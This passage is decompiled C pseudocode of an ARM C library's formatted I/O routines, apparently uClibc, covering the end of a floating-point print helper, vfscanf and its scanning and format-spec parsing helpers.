    }
    piVar19 = &local_9c;
    local_a0 = (byte *)((int)local_a0 + iVar26 + DAT_00021124);
    goto LAB_00021018;
  }
  iVar2 = __aeabi_dcmpeq(param_3,param_4,0,0);
  if (iVar2 == 0) {
    iVar2 = __aeabi_dcmplt(param_3,param_4,0,0);
    if (iVar2 != 0) {
      param_4 = param_4 + 0x80000000;
      local_32[4] = 0x2d;
    }
    uVar30 = __muldf3(param_3,param_4,0,DAT_00021120);
    iVar2 = __aeabi_dcmpeq(param_3,param_4,(int)uVar30,(int)((ulonglong)uVar30 >> 0x20));
    if (iVar2 != 0) goto LAB_00020ab0;
    iVar2 = __aeabi_dcmplt(param_3,param_4,0,DAT_00021128);
    if (iVar2 != 0) {
      iVar2 = 1;
    }
    iVar14 = iVar26 + DAT_0002112c;
    local_c0 = (byte *)0x8;
    iVar23 = 9;
    iVar20 = 0x100;
    do {
      uVar30 = CONCAT44(param_4,param_3);
      iVar23 = iVar23 + -1;
      puVar27 = (undefined4 *)(iVar23 * 8 + iVar14);
      if (iVar2 == 0) {
        uVar29 = __divdf3(param_3,param_4,*puVar27,puVar27[1]);
        iVar4 = __aeabi_dcmpge((int)uVar29,(int)((ulonglong)uVar29 >> 0x20),0,DAT_00021128);
        iVar3 = iVar20;
        uVar30 = CONCAT44(param_4,param_3);
        if (iVar4 != 0) goto LAB_00020bcc;
      }
      else {
        uVar29 = __muldf3(param_3,param_4,*puVar27,puVar27[1]);
        iVar3 = __aeabi_dcmplt((int)uVar29,(int)((ulonglong)uVar29 >> 0x20),0,DAT_00021130);
        if (iVar3 != 0) {
          iVar3 = -iVar20;
LAB_00020bcc:
          local_c0 = local_c0 + iVar3;
          uVar30 = uVar29;
        }
      }
      param_4 = (uint)((ulonglong)uVar30 >> 0x20);
      param_3 = (undefined4)uVar30;
      iVar20 = iVar20 >> 1;
    } while (iVar23 != 0);
    iVar2 = __aeabi_dcmpge(param_3,param_4,0,DAT_00021130);
    if (iVar2 != 0) {
      uVar30 = __divdf3(param_3,param_4,0,DAT_00021134);
      local_c0 = local_c0 + 1;
    }
  }
  else {
    uVar29 = __divdf3(0,DAT_0002111c,param_3,param_4);
    iVar2 = __aeabi_dcmplt((int)uVar29,(int)((ulonglong)uVar29 >> 0x20),0,0);
    if (iVar2 == 0) {
      local_c0 = (byte *)0xffffffff;
    }
    else {
      local_c0 = (byte *)0xffffffff;
      local_32[4] = 0x2d;
      uVar30 = CONCAT44(param_4,param_3);
    }
  }
  iVar2 = 0;
  pbVar24 = local_53 + 2;
  do {
    uVar16 = (undefined4)((ulonglong)uVar30 >> 0x20);
    uVar5 = __aeabi_d2uiz((int)uVar30,uVar16);
    uVar29 = __floatunsidf();
    uVar30 = __subdf3((int)uVar30,uVar16,(int)uVar29,(int)((ulonglong)uVar29 >> 0x20));
    uVar30 = __muldf3((int)uVar30,(int)((ulonglong)uVar30 >> 0x20),0,DAT_00021130);
    pbVar24 = pbVar24 + 9;
    iVar20 = 0;
    do {
      __aeabi_uidivmod(uVar5,10);
      iVar20 = iVar20 + 1;
      pbVar24[-iVar20] = extraout_r1 + 0x30;
      uVar5 = __aeabi_uidiv(uVar5,10);
    } while (iVar20 < 9);
    iVar2 = iVar2 + 1;
  } while (iVar2 == 1);
  if (uVar21 < 0x61) {
    local_3e = local_3e + -0x20;
    uVar21 = uVar21 + 0x20 & 0xff;
  }
  if (0 < iVar25 && uVar21 == 0x67) {
    iVar25 = iVar25 + -1;
  }
  iVar2 = iVar25;
  if ((uVar21 == 0x66) && (iVar2 = iVar25 + (int)local_c0, iVar2 + 1 < 0 != SCARRY4(iVar2,1))) {
    memset(local_53,0x30,0x11);
    local_c0 = (byte *)0xffffffff;
    iVar2 = -1;
  }
  local_53[1] = 0x30;
  local_53[0] = 0;
  if (iVar2 < 0x11) {
    pbVar6 = abStack_50 + iVar2;
    if (abStack_50[iVar2] < 0x35) {
      cVar1 = '\0';
    }
    else {
      cVar1 = '\x01';
    }
  }
  else {
    pbVar6 = abStack_40;
    cVar1 = '\0';
  }
  do {
    pbVar6 = pbVar6 + -1;
    bVar12 = *pbVar6 + cVar1;
    *pbVar6 = bVar12;
  } while (bVar12 == 0x30 || 0x39 < bVar12);
  pbVar8 = local_53 + 1;
  if (pbVar8 < pbVar6) {
    pbVar8 = local_53 + 2;
  }
  else {
    local_c0 = local_c0 + 1;
    pbVar6 = pbVar8;
  }
  pbVar6[1] = 0;
  cVar1 = local_3e;
  uVar13 = uVar21;
  if (uVar21 == 0x67) {
    if ((int)(local_c0 + 4) < 0 == SCARRY4((int)local_c0,4) && (int)local_c0 <= iVar2) {
      iVar25 = iVar2 - (int)local_c0;
      uVar13 = 0x66;
      goto LAB_00020df0;
    }
LAB_000210f8:
    pbVar7 = (byte *)0x0;
  }
  else {
    if (uVar21 != 0x66) goto LAB_000210f8;
LAB_00020df0:
    pbVar7 = local_c0;
    if ((int)local_c0 < 0) {
      pbVar8 = pbVar8 + -1;
      *pbVar8 = 0;
    }
  }
  local_a4 = 1;
  local_a0 = local_2a;
  local_a8 = 0xb0;
  pbVar9 = pbVar8 + 1;
  local_2a[0] = *pbVar8;
  local_2a[1] = 0;
  pbVar6 = pbVar6 + (1 - (int)pbVar9);
  if ((int)pbVar7 < 0) {
    piVar19 = &local_9c;
  }
  else {
    local_9c = 0x70;
    local_94 = pbVar9;
    if ((int)pbVar7 < (int)pbVar6) {
      if (pbVar7 == (byte *)0x0) {
        piVar19 = &local_9c;
      }
      else {
        local_98 = pbVar7;
        pbVar6 = pbVar6 + -(int)pbVar7;
        pbVar9 = pbVar9 + (int)pbVar7;
        piVar19 = &local_90;
      }
    }
    else {
      iVar2 = (int)pbVar7 - (int)pbVar6;
      local_98 = pbVar6;
      if (0 < iVar2) {
        piVar19 = local_84;
        pbVar6 = (byte *)0x0;
        pbVar7 = (byte *)0xffffffff;
        local_90 = 0xb0;
        local_8c = iVar2;
        local_88 = iVar26 + DAT_00021124 + 3;
        goto LAB_00020eb8;
      }
      piVar19 = &local_90;
      pbVar6 = (byte *)0x0;
    }
    pbVar7 = (byte *)0xffffffff;
  }
LAB_00020eb8:
  uVar15 = param_5[3];
  if (pbVar6 == (byte *)0x0 && (uVar15 & 0x10) == 0) {
    bVar28 = uVar21 == 0x67;
    iVar2 = uVar21 - 0x67;
    if (!bVar28) {
      iVar2 = iVar25;
    }
    if ((!bVar28 && iVar25 != 0) && iVar2 < 0 == (bVar28 && SBORROW4(uVar21,0x67)))
    goto LAB_00020ee8;
  }
  else {
LAB_00020ee8:
    *piVar19 = 0x70;
    piVar19[1] = 1;
    piVar19[2] = iVar26 + DAT_00021124 + 0x10;
    piVar19 = piVar19 + 3;
  }
  pbVar7 = pbVar7 + 1;
  if ((int)pbVar7 < 0) {
    *piVar19 = 0xb0;
    piVar19[1] = -(int)pbVar7;
    piVar19[2] = iVar26 + DAT_00021124 + 3;
    piVar19 = piVar19 + 3;
  }
  if (pbVar6 != (byte *)0x0) {
    *piVar19 = 0x70;
    piVar19[2] = (int)pbVar9;
    piVar19[1] = (int)pbVar6;
    piVar19 = piVar19 + 3;
  }
  if (((uVar21 != 0x67) || ((uVar15 & 0x10) != 0)) && ((int)pbVar6 - (int)pbVar7 < iVar25)) {
    *piVar19 = 0xb0;
    piVar19[1] = iVar25 - ((int)pbVar6 - (int)pbVar7);
    piVar19[2] = iVar26 + DAT_00021124 + 3;
    piVar19 = piVar19 + 3;
  }
  if (uVar13 != 0x66) {
    local_32[3] = 0;
    pbVar6 = (byte *)0x0;
    if (-1 < (int)local_c0) {
      pbVar24 = (byte *)0x2b;
      pbVar6 = local_c0;
    }
    cVar22 = (char)pbVar24;
    if (-1 >= (int)local_c0) {
      pbVar6 = (byte *)-(int)local_c0;
      cVar22 = '-';
    }
    iVar25 = 2;
    pcVar18 = local_32 + 3;
    do {
      do {
        pcVar17 = pcVar18;
        __aeabi_idivmod(pbVar6,10);
        pcVar18 = pcVar17 + -1;
        *pcVar18 = extraout_r1_00 + '0';
        pbVar6 = (byte *)__divsi3(pbVar6,10);
        iVar25 = iVar25 + 1;
      } while (iVar25 == 3);
    } while (pbVar6 != (byte *)0x0);
    pcVar17[-2] = cVar22;
    pcVar17[-3] = cVar1;
    *piVar19 = 0x70;
    piVar19[1] = iVar25;
    piVar19[2] = (int)(pcVar17 + -3);
    piVar19 = piVar19 + 3;
  }
LAB_00021018:
  piVar10 = &local_a4;
  do {
    piVar11 = piVar10 + 3;
    local_bc = local_bc - *piVar10;
    piVar10 = piVar11;
  } while (piVar11 < piVar19);
  local_b0 = (uint)(byte)local_32[4];
  if (local_b0 != 0) {
    local_b0 = 1;
  }
  local_bc = local_bc - local_b0;
  local_ac = local_32 + 4;
  local_b4 = 0xa0;
  if (0 < local_bc) {
    if ((param_5[3] & 8U) == 0) {
      if (param_5[4] == 0x30) {
        local_a4 = local_a4 + local_bc;
      }
      else {
        local_b0 = local_b0 + local_bc;
      }
    }
    else {
      *piVar19 = 0xa0;
      piVar19[1] = local_bc;
      piVar19[2] = iVar26 + DAT_00021124 + 3;
      piVar19 = piVar19 + 3;
    }
  }
  iVar25 = 0;
  piVar10 = &local_b4;
  do {
    iVar26 = (*param_6)(param_1,*piVar10,piVar10[1],piVar10[2]);
    piVar11 = piVar10 + 1;
    piVar10 = piVar10 + 3;
    if (iVar26 != *piVar11) {
      return -1;
    }
    iVar25 = iVar25 + iVar26;
  } while (piVar10 < piVar19);
  return iVar25;
}

// ---- scan_getwc @ 00021138 ----

size_t scan_getwc(undefined4 *param_1)

{
  size_t sVar1;
  int iVar2;
  int extraout_r3;
  int iVar3;
  wchar_t local_28;
  char local_21 [5];
  
  iVar3 = param_1[4] + -1;
  param_1[4] = iVar3;
  if (iVar3 < 0) {
    sVar1 = 0xffffffff;
    *(byte *)((int)param_1 + 0x19) = *(byte *)((int)param_1 + 0x19) | 2;
  }
  else {
    sVar1 = 0xfffffffd;
    param_1[4] = 0x7fffffff;
    do {
      iVar2 = __scan_getc(param_1);
      if (iVar2 < 0) break;
      local_21[0] = (char)*param_1;
      sVar1 = mbrtowc(&local_28,local_21,1,(mbstate_t *)(param_1 + 7));
      if (-1 < (int)sVar1) goto LAB_000211d4;
    } while (sVar1 == 0xfffffffe);
    if (sVar1 == 0xfffffffd) {
      local_28 = L'\xffffffff';
      sVar1 = 0xffffffff;
LAB_000211d4:
      param_1[9] = local_28;
    }
    else {
      iVar2 = __aeabi_read_tp();
      *(undefined4 *)(iVar2 + *(int *)(extraout_r3 + 0x211ec)) = 0x54;
      *(undefined1 *)((int)param_1 + 0x1b) = 1;
    }
    param_1[4] = iVar3;
  }
  return sVar1;
}

// ---- vfscanf @ 00021210 ----

int vfscanf(FILE *__s,char *__format,__gnuc_va_list __arg)

{
  byte bVar1;
  ushort uVar2;
  char cVar3;
  _IO_FILE *p_Var4;
  int iVar5;
  int iVar6;
  undefined4 uVar7;
  undefined4 extraout_r1;
  undefined4 extraout_r1_00;
  ushort uVar8;
  int *extraout_r2;
  int *piVar9;
  int *extraout_r2_00;
  int iVar10;
  uint uVar11;
  uint *puVar12;
  uint uVar13;
  byte *pbVar14;
  ushort uVar15;
  ushort uVar16;
  bool bVar17;
  undefined4 *local_204;
  uint local_200;
  char acStack_1f8 [93];
  char local_19b;
  undefined4 local_f8 [9];
  int local_d4;
  int local_d0;
  uint *local_cc;
  byte *local_c8;
  int local_c4;
  undefined4 local_c0;
  uint local_bc;
  int local_b8;
  byte local_b4;
  undefined1 local_b3;
  uint auStack_af [16];
  int local_6c;
  int local_68;
  FILE *local_64;
  int local_60;
  int local_5c;
  char *local_58;
  undefined1 local_54;
  byte local_53;
  char local_51;
  undefined4 local_50;
  uint local_48;
  int local_40;
  undefined4 local_3c;
  undefined4 local_30;
  uint auStack_2c [2];
  
  local_d4 = -1;
  memset(local_f8,0,0x24);
  p_Var4 = __s->_chain;
  iVar6 = DAT_00021968 + 0x21250;
  if (p_Var4 == (_IO_FILE *)0x0) {
    iVar5 = __aeabi_read_tp();
    if (__s->_old_offset != iVar5 + -0x490) {
      uVar7 = 1;
      piVar9 = &__s->_fileno;
      do {
        iVar10 = *piVar9;
        bVar17 = true;
        if (iVar10 != 0) goto LAB_000212a0;
        (*(code *)&SUB_ffff0fc0)(0,uVar7);
        uVar7 = extraout_r1;
        piVar9 = extraout_r2;
      } while (!bVar17);
      iVar10 = 0;
LAB_000212a0:
      if (iVar10 != 0) {
        __lll_lock_wait_private(&__s->_fileno);
      }
      __s->_old_offset = iVar5 + -0x490;
    }
    __s->_flags2 = __s->_flags2 + 1;
  }
  __init_scan_cookie(&local_6c,__s);
  iVar5 = DAT_00021970;
  local_40 = iVar6 + DAT_0002196c;
  local_54 = *(undefined1 *)((int)&local_64->_flags + 3);
  uVar16 = 1;
  local_30 = local_3c;
  local_c4 = 0;
  local_204 = (undefined4 *)__arg;
LAB_00021870:
  if (*__format != 0) {
    local_53 = local_53 & 1;
    local_b4 = 1;
    local_b3 = 0;
    local_b8 = 0x7fffffff;
    local_5c = 0x7fffffff;
    pbVar14 = (byte *)__format;
    if ((*(ushort *)((uint)(byte)*__format * 2 + *(int *)(iVar6 + iVar5)) & 0x20) != 0) {
      do {
        __format = (char *)pbVar14;
        pbVar14 = (byte *)__format + 1;
      } while ((*(ushort *)((uint)((byte *)__format)[1] * 2 + *(int *)(iVar6 + iVar5)) & 0x20) != 0)
      ;
      local_bc = 0x17;
LAB_0002144c:
      do {
        iVar10 = __scan_getc(&local_6c);
        if (iVar10 < 0) break;
      } while ((*(ushort *)(local_6c * 2 + *(int *)(iVar6 + iVar5)) & 0x20) != 0);
      __scan_ungetc(&local_6c);
      if (local_bc == 0x17) goto LAB_00021860;
LAB_00021490:
      local_5c = local_b8;
      if (local_b8 != 0) {
        if (local_bc == 0x16) goto LAB_0002183c;
        if (local_bc == 0) {
          if (local_b4 != 0) {
            _store_inttype(local_cc,local_c0,local_60,local_60 >> 0x1f);
          }
          goto LAB_00021860;
        }
        if ((int)local_bc < 0x10) {
          iVar10 = __psfs_do_numeric(local_f8,&local_6c);
          if (iVar10 != -1) {
            if (-1 < iVar10) {
              uVar16 = 0;
              goto LAB_00021860;
            }
            uVar16 = 0;
          }
        }
        else if ((int)local_bc < 0x12) {
LAB_000216e0:
          if (0xf < (int)local_bc) {
            puVar12 = auStack_2c;
            if (local_b4 != 0) {
              puVar12 = local_cc;
            }
            local_50 = 0;
            if (local_bc != 0x10) {
              if (local_bc == 0x11) {
                bVar17 = true;
                while (iVar10 = scan_getwc(&local_6c), -1 < iVar10) {
                  uVar16 = 0;
                  if ((local_48 < 0x100) &&
                     ((*(ushort *)(local_48 * 2 + *(int *)(iVar6 + iVar5)) & 0x20) != 0))
                  goto LAB_00021814;
                  *puVar12 = local_48;
                  bVar17 = false;
                  puVar12 = puVar12 + local_b4;
                }
              }
              else {
                bVar17 = true;
                while (iVar10 = scan_getwc(&local_6c), -1 < iVar10) {
                  uVar16 = 0;
                  if (local_48 < 0x100) {
                    if (acStack_1f8[local_48] == '\0') goto LAB_00021814;
                  }
                  else if (local_200 != 0) goto LAB_00021814;
                  *puVar12 = local_48;
                  bVar17 = false;
                  puVar12 = puVar12 + local_b4;
                }
              }
              goto LAB_00021818;
            }
            if (local_5c == 0x7fffffff) {
              local_5c = 1;
            }
            while (iVar10 = scan_getwc(&local_6c), -1 < iVar10) {
              *puVar12 = local_48;
              uVar16 = 0;
              puVar12 = puVar12 + local_b4;
            }
LAB_00021740:
            __scan_ungetc(&local_6c);
            if (local_5c < 1) goto LAB_000216cc;
          }
        }
        else {
          puVar12 = auStack_af;
          if (local_b4 != 0) {
            puVar12 = local_cc;
          }
          if (local_bc == 0x13) {
            if (local_b8 == 0x7fffffff) {
              local_5c = 1;
            }
            while (iVar10 = __scan_getc(&local_6c), -1 < iVar10) {
              *(char *)puVar12 = (char)local_6c;
              uVar16 = 0;
              puVar12 = (uint *)((int)puVar12 + (uint)local_b4);
            }
            goto LAB_00021740;
          }
          if (local_bc == 0x14) {
            uVar15 = 1;
            while ((iVar10 = __scan_getc(&local_6c), -1 < iVar10 &&
                   (uVar2 = *(ushort *)(local_6c * 2 + *(int *)(iVar6 + iVar5)),
                   uVar8 = uVar2 & 0x20, (uVar2 & 0x20) == 0))) {
              *(char *)puVar12 = (char)local_6c;
              puVar12 = (uint *)((int)puVar12 + (uint)local_b4);
              uVar15 = uVar8;
              uVar16 = uVar8;
            }
          }
          else {
            bVar17 = ((byte *)__format)[1] == 0x5e;
            uVar13 = (uint)bVar17;
            pbVar14 = (byte *)__format + 1;
            if (bVar17) {
              pbVar14 = (byte *)__format + 2;
            }
            __format = (char *)pbVar14;
            memset(acStack_1f8,uVar13,0x100);
            bVar1 = *__format;
            local_200 = uVar13 ^ 1;
            if (bVar1 == 0x5d) {
              __format = (char *)((byte *)__format + 1);
            }
            cVar3 = (char)local_200;
            if (bVar1 == 0x5d) {
              local_19b = cVar3;
            }
            while (bVar1 = *__format, bVar1 != 0x5d) {
              if (bVar1 == 0) goto LAB_0002187c;
              pbVar14 = (byte *)__format;
              if (bVar1 == 0x2d) {
                if ((((byte *)__format)[1] != 0x5d) &&
                   (((byte *)__format)[-1] < ((byte *)__format)[1])) {
                  uVar13 = (uint)((byte *)__format)[-1];
                  do {
                    uVar11 = uVar13 + 1;
                    acStack_1f8[uVar13 + 1] = cVar3;
                    uVar13 = uVar11;
                    pbVar14 = (byte *)__format + 1;
                  } while ((int)uVar11 < (int)(uint)((byte *)__format)[1]);
                }
              }
              acStack_1f8[*pbVar14] = cVar3;
              __format = (char *)(pbVar14 + 1);
            }
            if (local_bc == 0x12) goto LAB_000216e0;
            uVar15 = 1;
            while (iVar10 = __scan_getc(&local_6c), -1 < iVar10) {
              uVar16 = 0;
              if (acStack_1f8[local_6c] == '\0') {
                uVar16 = 0;
                break;
              }
              *(char *)puVar12 = (char)local_6c;
              uVar15 = 0;
              puVar12 = (uint *)((int)puVar12 + (uint)local_b4);
            }
          }
          __scan_ungetc(&local_6c);
          if (uVar15 == 0) {
            *(undefined1 *)puVar12 = 0;
            goto LAB_000216cc;
          }
        }
      }
      goto LAB_0002187c;
    }
    if ((byte)*__format == 0x25) {
      __format = (char *)((byte *)__format + 1);
      if (*__format == 0x25) {
        local_bc = 0x16;
      }
      else {
        local_c8 = (byte *)__format;
        iVar10 = __psfs_parse_spec(local_f8);
        if (iVar10 < 0) goto LAB_0002187c;
        __format = (char *)((byte *)__format + iVar10);
        if (local_b4 != 0) {
          if (local_d4 == -2) {
            local_cc = (uint *)*local_204;
            local_204 = local_204 + 1;
          }
          else {
            while( true ) {
              if (local_d0 <= local_d4) break;
              uVar7 = *local_204;
              local_204 = local_204 + 1;
              local_f8[local_d4 + 1] = uVar7;
              local_d4 = local_d4 + 1;
            }
            local_cc = (uint *)local_f8[local_d0];
          }
        }
      }
      if ((DAT_00021974 >> (local_bc & 0xff) & 1U) == 0) goto LAB_0002144c;
      goto LAB_00021490;
    }
LAB_0002183c:
    local_b8 = local_5c;
    uVar13 = __scan_getc(&local_6c);
    if (uVar13 == (byte)*__format) goto LAB_00021860;
    __scan_ungetc(&local_6c);
  }
LAB_0002187c:
  if (((__s->_flags & 8) != 0) || ((*__format != 0 && uVar16 != 0 && ((__s->_flags & 4) != 0)))) {
    local_c4 = -1;
  }
  if ((local_53 & 1) != 0) {
    ungetc(local_68,local_64);
    if (local_60 != 0) {
      local_58 = (char *)0x0;
    }
    local_64->_IO_backup_base = local_58;
  }
  if ((p_Var4 == (_IO_FILE *)0x0) && (iVar6 = __s->_flags2 + -1, __s->_flags2 = iVar6, iVar6 == 0))
  {
    __s->_old_offset = 0;
    do {
      uVar13 = __s->_fileno;
      uVar7 = 0;
      piVar9 = &__s->_fileno;
      do {
        uVar11 = *piVar9;
        bVar17 = uVar13 <= uVar11;
        if (uVar11 != uVar13) break;
        (*(code *)&SUB_ffff0fc0)(uVar13,uVar7);
        uVar7 = extraout_r1_00;
        piVar9 = extraout_r2_00;
        uVar11 = uVar13;
      } while (!bVar17);
    } while (uVar11 != uVar13);
    if (1 < (int)uVar11) {
      software_interrupt(0);
    }
  }
  return local_c4;
LAB_00021814:
  uVar16 = 0;
LAB_00021818:
  __scan_ungetc(&local_6c);
  if ((bVar17) || (local_51 != '\0')) goto LAB_0002187c;
  *puVar12 = 0;
LAB_000216cc:
  local_c4 = local_c4 + (uint)local_b4;
LAB_00021860:
  __format = (char *)((byte *)__format + 1);
  if ((__s->_flags & 8) != 0) goto LAB_0002187c;
  goto LAB_00021870;
}

// ---- sc_getc @ 00021978 ----

void sc_getc(int param_1)

{
  fgetc_unlocked(*(FILE **)(param_1 + 8));
  return;
}

// ---- __init_scan_cookie @ 00021994 ----

void __init_scan_cookie(int param_1,ushort *param_2)

{
  ushort uVar1;
  int iVar2;
  uint unaff_lr;
  bool bVar3;
  
  *(undefined1 *)(param_1 + 0x19) = 0;
  uVar1 = *param_2;
  *(undefined4 *)(param_1 + 0xc) = 0;
  bVar3 = (uVar1 & 2) != 0;
  if (bVar3) {
    unaff_lr = *(uint *)(param_2 + 0x14);
  }
  if (!bVar3) {
    unaff_lr = uVar1 & 2;
  }
  iVar2 = DAT_000219f8 + 0x219c0 + DAT_000219fc;
  *(ushort **)(param_1 + 8) = param_2;
  *(undefined4 *)(param_1 + 0x38) = 0x2e;
  *(uint *)(param_1 + 0x14) = unaff_lr;
  *(undefined1 *)(param_1 + 0x1b) = 0;
  *(int *)(param_1 + 0x3c) = iVar2;
  *(undefined4 *)(param_1 + 0x34) = 1;
  *(undefined1 *)(param_1 + 0x1a) = 0;
  *(int *)(param_1 + 0x30) = iVar2;
  return;
}

// ---- __scan_getc @ 00021a00 ----

void __scan_getc(undefined4 *param_1)

{
  byte bVar1;
  int iVar2;
  
  iVar2 = param_1[4];
  param_1[4] = iVar2 + -1;
  bVar1 = *(byte *)((int)param_1 + 0x19);
  *param_1 = 0xffffffff;
  if (iVar2 + -1 < 0) {
LAB_00021a60:
    *(byte *)((int)param_1 + 0x19) = bVar1 | 2;
  }
  else {
    if (bVar1 == 0) {
      iVar2 = (*(code *)param_1[0xb])(param_1);
      if (iVar2 == -1) {
        bVar1 = *(byte *)((int)param_1 + 0x19);
        goto LAB_00021a60;
      }
      param_1[1] = iVar2;
    }
    else {
      *(undefined1 *)((int)param_1 + 0x19) = 0;
    }
    param_1[3] = param_1[3] + 1;
    *param_1 = param_1[1];
  }
  return;
}

// ---- __scan_ungetc @ 00021a84 ----

void __scan_ungetc(undefined4 *param_1)

{
  char cVar1;
  undefined1 uVar2;
  int iVar3;
  
  cVar1 = *(char *)((int)param_1 + 0x19);
  iVar3 = param_1[4] + 1;
  param_1[4] = iVar3;
  if (cVar1 == '\x02') {
    *param_1 = param_1[1];
    iVar3 = 0;
  }
  uVar2 = (undefined1)iVar3;
  if (cVar1 != '\x02') {
    if (cVar1 != '\0') {
      return;
    }
    param_1[3] = param_1[3] + -1;
    uVar2 = 1;
  }
  *(undefined1 *)((int)param_1 + 0x19) = uVar2;
  return;
}

// ---- __psfs_parse_spec @ 00021ac8 ----

int __psfs_parse_spec(int param_1)

{
  bool bVar1;
  int iVar2;
  char *pcVar3;
  uint uVar4;
  byte *pbVar5;
  uint uVar6;
  int extraout_r3;
  int iVar7;
  int iVar8;
  byte *pbVar9;
  byte bVar10;
  char *pcVar11;
  
  iVar2 = DAT_00021d70;
  pbVar9 = *(byte **)(param_1 + 0x30);
  uVar6 = *pbVar9 - 0x30;
  iVar7 = DAT_00021d6c + 0x21ae8;
  if (uVar6 < 10) {
    iVar8 = 0;
    do {
      if (iVar8 <= iVar2) {
        uVar6 = (uint)**(byte **)(param_1 + 0x30);
        *(byte **)(param_1 + 0x30) = *(byte **)(param_1 + 0x30) + 1;
      }
      uVar4 = (uint)**(byte **)(param_1 + 0x30);
      if (iVar8 <= iVar2) {
        iVar8 = iVar8 * 10 + (uVar6 - 0x30);
      }
      uVar6 = uVar4 - 0x30;
    } while (uVar6 < 10);
    if (uVar4 != 0x24) {
      if (*(int *)(param_1 + 0x24) < 0) {
        *(int *)(param_1 + 0x40) = iVar8;
        *(undefined4 *)(param_1 + 0x24) = 0xfffffffe;
LAB_00021c30:
        pcVar11 = (char *)(iVar7 + DAT_00021d78);
        do {
          if (**(char **)(param_1 + 0x30) == *pcVar11) {
            *(char **)(param_1 + 0x30) = *(char **)(param_1 + 0x30) + 1;
            break;
          }
          pcVar11 = pcVar11 + 1;
        } while (*pcVar11 != '\0');
        if (((int)pcVar11 - (iVar7 + DAT_00021d78) < 2) && (**(char **)(param_1 + 0x30) == *pcVar11)
           ) {
          *(char **)(param_1 + 0x30) = *(char **)(param_1 + 0x30) + 1;
          pcVar11 = pcVar11 + 8;
        }
        iVar2 = DAT_00021d7c;
        bVar10 = pcVar11[8];
        uVar6 = (uint)bVar10 << 8;
        *(uint *)(param_1 + 0x38) = uVar6;
        pcVar11 = (char *)(iVar7 + iVar2);
        do {
          if (**(char **)(param_1 + 0x30) == *pcVar11) {
            iVar2 = (int)pcVar11 - (iVar7 + DAT_00021d7c);
            for (pbVar5 = (byte *)(iVar7 + DAT_00021d80); (int)(uint)*pbVar5 < iVar2;
                pbVar5 = pbVar5 + 1) {
            }
            if ((ushort)((ushort)(*(byte *)(param_1 + 0x45) | bVar10) &
                        ~*(ushort *)((int)pbVar5 * 2 + (DAT_00021d80 * -2 - iVar7) + DAT_00021d84))
                == 0) {
              if (iVar2 == 1) {
                *(undefined4 *)(param_1 + 0x38) = 0x400;
              }
              else if ((0x12 < iVar2) && ((uVar6 & 0x400) != 0)) {
                iVar2 = iVar2 + -3;
              }
              *(int *)(param_1 + 0x3c) = iVar2;
              return *(int *)(param_1 + 0x30) - (int)pbVar9;
            }
            break;
          }
          pcVar11 = pcVar11 + 1;
        } while (*pcVar11 != '\0');
      }
LAB_00021d48:
      iVar2 = __aeabi_read_tp();
      *(undefined4 *)(iVar2 + *(int *)(extraout_r3 + 0x21d58)) = 0x16;
      return -1;
    }
    *(byte **)(param_1 + 0x30) = *(byte **)(param_1 + 0x30) + 1;
    bVar1 = false;
  }
  else {
    iVar8 = 0;
    bVar1 = true;
  }
  pcVar11 = (char *)(iVar7 + DAT_00021d74);
  do {
    bVar10 = 0x10;
    pcVar3 = pcVar11;
    while (*pcVar3 != **(char **)(param_1 + 0x30)) {
      pcVar3 = pcVar3 + 1;
      bVar10 = bVar10 << 1;
      if (*pcVar3 == '\0') {
        if ((*(byte *)(param_1 + 0x45) & 0x10) == 0) {
          if (bVar1) {
            if (-1 < *(int *)(param_1 + 0x24)) goto LAB_00021d48;
            *(undefined4 *)(param_1 + 0x24) = 0xfffffffe;
          }
          else {
            if ((*(int *)(param_1 + 0x24) == -2) || (8 < iVar8 - 1U)) goto LAB_00021d48;
            *(uint *)(param_1 + 0x28) = iVar8 - 1U;
          }
        }
        else {
          *(undefined1 *)(param_1 + 0x44) = 0;
        }
        iVar2 = DAT_00021d70;
        iVar8 = 0;
        while( true ) {
          uVar6 = **(byte **)(param_1 + 0x30) - 0x30;
          if (9 < (uVar6 & 0xff)) break;
          if (iVar8 <= iVar2) {
            iVar8 = iVar8 * 10 + uVar6;
            *(byte **)(param_1 + 0x30) = *(byte **)(param_1 + 0x30) + 1;
            *(int *)(param_1 + 0x40) = iVar8;
          }
        }
        goto LAB_00021c30;
      }
    }
    *(char **)(param_1 + 0x30) = *(char **)(param_1 + 0x30) + 1;
    *(byte *)(param_1 + 0x45) = *(byte *)(param_1 + 0x45) | bVar10;
  } while( true );
}

// ---- __psfs_do_numeric @ 00021d8c ----

undefined4 __psfs_do_numeric(int param_1,uint *param_2)

{
  bool bVar1;
  bool bVar2;
  char *pcVar3;
  int iVar4;
  undefined4 uVar5;
  int iVar6;
  uint uVar7;
  byte bVar8;
  byte *pbVar9;
  undefined4 uVar10;
  undefined8 *puVar11;
  char *__dest;
  uint uVar12;
  int iVar13;
  int iVar14;
  undefined8 uVar15;
  char local_d3;
  char local_d2 [166];
  undefined1 auStack_2c [8];
  
  iVar6 = *(int *)(param_1 + 0x3c);
  iVar13 = DAT_000222e8 + 0x21da4;
  bVar8 = *(byte *)(iVar6 + iVar13 + DAT_000222ec + -1);
  uVar12 = (uint)bVar8;
  if (iVar6 == 1) {
    pbVar9 = (byte *)(iVar13 + DAT_000222f0);
    do {
      iVar4 = __scan_getc(param_2);
      if ((iVar4 < 0) || ((uint)*pbVar9 != *param_2)) {
        __scan_ungetc(param_2);
        if ((byte *)(iVar13 + DAT_000222f0) < pbVar9) goto LAB_000222d0;
        goto LAB_00021e48;
      }
      pbVar9 = pbVar9 + 1;
    } while (*pbVar9 != 0);
    if (*(char *)(param_1 + 0x44) != '\0') {
      *(int *)(param_1 + 0x34) = *(int *)(param_1 + 0x34) + 1;
      _store_inttype(*(undefined4 *)(param_1 + 0x2c),*(undefined4 *)(param_1 + 0x38),0,0);
      return 0;
    }
LAB_000222d8:
    uVar5 = 0;
  }
  else {
LAB_00021e48:
    __scan_getc(param_2);
    uVar7 = *param_2;
    if ((int)uVar7 < 0) {
      return 0xffffffff;
    }
    __dest = &local_d3;
    if (uVar7 == 0x2d || uVar7 == 0x2b) {
      local_d3 = (char)uVar7;
      __scan_getc(param_2);
      __dest = local_d2;
    }
    if ((bVar8 & 0xef) == 0) {
      if (*param_2 != 0x30) {
        if (uVar12 == 0) {
LAB_00021ef4:
          uVar12 = 10;
        }
        goto LAB_00021ef8;
      }
      __scan_getc(param_2);
      if ((*param_2 | 0x20) != 0x78) {
        __scan_ungetc(param_2);
        *param_2 = 0x30;
        if (7 < *(int *)(param_1 + 0x3c)) goto LAB_00021ef4;
        uVar12 = (bVar8 >> 1) + 8;
